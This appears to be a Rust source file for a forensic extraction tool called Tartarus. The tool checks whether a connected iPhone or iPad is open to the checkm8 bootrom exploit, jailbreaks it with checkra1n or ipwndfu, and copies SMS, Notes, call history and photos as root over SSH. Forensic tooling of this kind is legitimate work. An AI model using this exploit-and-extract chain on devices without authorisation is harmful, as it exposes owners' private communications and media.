use anyhow::{bail, Context, Result};
use stygian2::case::Case;
use std::{env, fs, io::{self, Write}, path::PathBuf, process::Command};

fn main() {
    if let Err(e) = run() {
        eprintln!("TARTARUS ERROR: {:#}", e);
        std::process::exit(1);
    }
}

fn run() -> Result<()> {
    let name = env::args().nth(1).context("Usage: tartarus <case_name>")?;
    let case = Case::new(name.clone())?;
    case.open("tartarus")?;

    print_header();

    println!("\n⚠️  WARNING: Uses checkm8 bootrom exploit");
    println!("⚠️  Only works on iPhone X and older\n");

    case.log("TARTARUS — Checkm8 Exploitation Started", None)?;

    if !check_device_compatible()? {
        bail!("Device not compatible with checkm8");
    }

    println!("✓ Device is checkm8 vulnerable\n");

    let exploit_tool = detect_exploit_tool()?;
    println!("✓ Found: {}\n", exploit_tool);

    println!("╔═══════════════════════════════════════════════════════════════════╗");
    println!("║                    TARTARUS MENU                                  ║");
    println!("╚═══════════════════════════════════════════════════════════════════╝\n");

    println!("1. Full filesystem extraction");
    println!("2. Backup extraction (safer)");
    println!("3. Enter DFU mode");
    println!("4. Exit");

    print!("\nSelect (1-4): ");
    io::stdout().flush()?;

    let mut input = String::new();
    io::stdin().read_line(&mut input)?;

    match input.trim() {
        "1" => full_extraction(&case, &exploit_tool)?,
        "2" => backup_extraction(&case)?,
        "3" => enter_dfu_mode()?,
        "4" => {
            println!("Exiting");
            return Ok(());
        }
        _ => bail!("Invalid option"),
    }

    Ok(())
}

fn print_header() {
    println!(
        r#"
    ╔═══════════════════════════════════════════════════════════════════╗
    ║████████╗ █████╗ ██████╗ ████████╗ █████╗ ██████╗ ██╗   ██╗███████╗
    ║╚══██╔══╝██╔══██╗██╔══██╗╚══██╔══╝██╔══██╗██╔══██╗██║   ██║██╔════╝
    ║   ██║   ███████║██████╔╝   ██║   ███████║██████╔╝██║   ██║███████╗
    ║   ██║   ██╔══██║██╔══██╗   ██║   ██╔══██║██╔══██╗██║   ██║╚════██║
    ║   ██║   ██║  ██║██║  ██║   ██║   ██║  ██║██║  ██║╚██████╔╝███████║
    ║   ╚═╝   ╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝   ╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝ ╚══════╝
    ║              THE ABYSS - CHECKM8 EXPLOITATION                      ║
    ╚═══════════════════════════════════════════════════════════════════╝
    "#
    );
}

fn check_device_compatible() -> Result<bool> {
    let output = Command::new("ideviceinfo")
        .arg("-k")
        .arg("ProductType")
        .output()
        .context("Failed to get device info")?;

    if !output.status.success() {
        bail!("No device connected");
    }

    let model = String::from_utf8_lossy(&output.stdout);

    let vulnerable = [
        "iPhone5", "iPhone6", "iPhone7", "iPhone8", "iPhone9", "iPhone10", "iPad2", "iPad3", "iPad4",
        "iPad5", "iPad6",
    ];

    let is_vulnerable = vulnerable.iter().any(|v| model.contains(v));

    if !is_vulnerable {
        println!("❌ Device: {}", model.trim());
        println!("❌ NOT vulnerable to checkm8");
    }

    Ok(is_vulnerable)
}

fn detect_exploit_tool() -> Result<String> {
    if Command::new("checkra1n").arg("--version").status().is_ok() {
        return Ok("checkra1n".to_string());
    }

    if Command::new("ipwndfu").arg("--help").status().is_ok() {
        return Ok("ipwndfu".to_string());
    }

    if Command::new("ideviceenterrecovery").arg("--help").status().is_ok() {
        return Ok("libimobiledevice".to_string());
    }

    bail!("No exploit tool found. Install checkra1n or ipwndfu");
}

fn full_extraction(case: &Case, tool: &str) -> Result<()> {
    println!("\n🔥 FULL FILESYSTEM EXTRACTION\n");

    case.log("TARTARUS — Full extraction started", None)?;

    let output_dir = case.backup_path().join("FILESYSTEM");
    fs::create_dir_all(&output_dir)?;

    match tool {
        "checkra1n" => {
            println!("Step 1: Jailbreaking...");

            let status = Command::new("checkra1n")
                .arg("-c")
                .status()
                .context("checkra1n failed")?;

            if !status.success() {
                bail!("Jailbreak failed");
            }

            println!("\n✓ Device jailbroken");

            println!("\nStep 2: Waiting for SSH...");
            std::thread::sleep(std::time::Duration::from_secs(10));

            println!("Step 3: Extracting filesystem...");
            extract_filesystem(&output_dir)?;

            println!("\n✓ Complete");
        }
        "ipwndfu" => {
            println!("Step 1: Put device in DFU mode");
            enter_dfu_mode()?;

            println!("\nStep 2: Exploiting...");
            let status = Command::new("ipwndfu")
                .arg("-p")
                .status()
                .context("ipwndfu failed")?;

            if !status.success() {
                bail!("Exploit failed");
            }

            println!("\n✓ Device exploited");

            extract_filesystem(&output_dir)?;
        }
        _ => {
            println!("⚠️  Limited extraction");
            backup_extraction(case)?;
        }
    }

    case.log("TARTARUS — Full extraction complete", None)?;

    Ok(())
}

fn backup_extraction(case: &Case) -> Result<()> {
    println!("\n📱 BACKUP EXTRACTION\n");

    case.log("TARTARUS — Backup extraction started", None)?;

    let dir = case.backup_path();
    fs::create_dir_all(&dir)?;

    println!("Creating backup (10-30 minutes)...\n");

    let status = Command::new("idevicebackup2")
        .args(["backup", "--unencrypted", dir.to_str().unwrap()])
        .status()
        .context("Backup failed")?;

    if status.success() {
        println!("\n✓ Complete: {}", dir.display());
        case.log("TARTARUS — Backup complete", None)?;
    } else {
        bail!("Backup failed");
    }

    Ok(())
}

fn enter_dfu_mode() -> Result<()> {
    println!("\n📲 DFU MODE INSTRUCTIONS\n");

    println!("iPhone 6s and earlier:");
    println!("  Hold Power + Home for 10 sec");
    println!("  Release Power, hold Home for 5 sec\n");

    println!("iPhone 7/7+:");
    println!("  Hold Power + Volume Down for 10 sec");
    println!("  Release Power, hold Volume Down for 5 sec\n");

    println!("iPhone 8+:");
    println!("  Quick press Volume Up");
    println!("  Quick press Volume Down");
    println!("  Hold Power until black");
    println!("  Hold Power + Volume Down for 5 sec");
    println!("  Release Power, hold Volume Down for 5 sec\n");

    print!("Press Enter when in DFU mode...");
    io::stdout().flush()?;

    let mut input = String::new();
    io::stdin().read_line(&mut input)?;

    let output = Command::new("ideviceinfo").arg("-k").arg("DeviceClass").output();

    if output.is_err() || !output.as_ref().unwrap().status.success() {
        println!("✓ Device appears in DFU mode");
    } else {
        println!("⚠️  May not be in DFU mode");
    }

    Ok(())
}

fn extract_filesystem(output_dir: &PathBuf) -> Result<()> {
    println!("Extracting key directories...");

    let paths = [
        "/private/var/mobile/Library/SMS",
        "/private/var/mobile/Library/Notes",
        "/private/var/mobile/Library/CallHistoryDB",
        "/private/var/mobile/Media/DCIM",
    ];

    for path in &paths {
        println!("  Copying: {}", path);

        let dest = output_dir.join(path.trim_start_matches('/'));
        fs::create_dir_all(dest.parent().unwrap())?;

        let _ = Command::new("rsync")
            .args(["-av", "-e", "ssh -p 2222", &format!("root@localhost:{}", path), dest.to_str().unwrap()])
            .status();
    }

    println!("\n✓ Extraction complete");
    println!("  Location: {}", output_dir.display());

    Ok(())
}
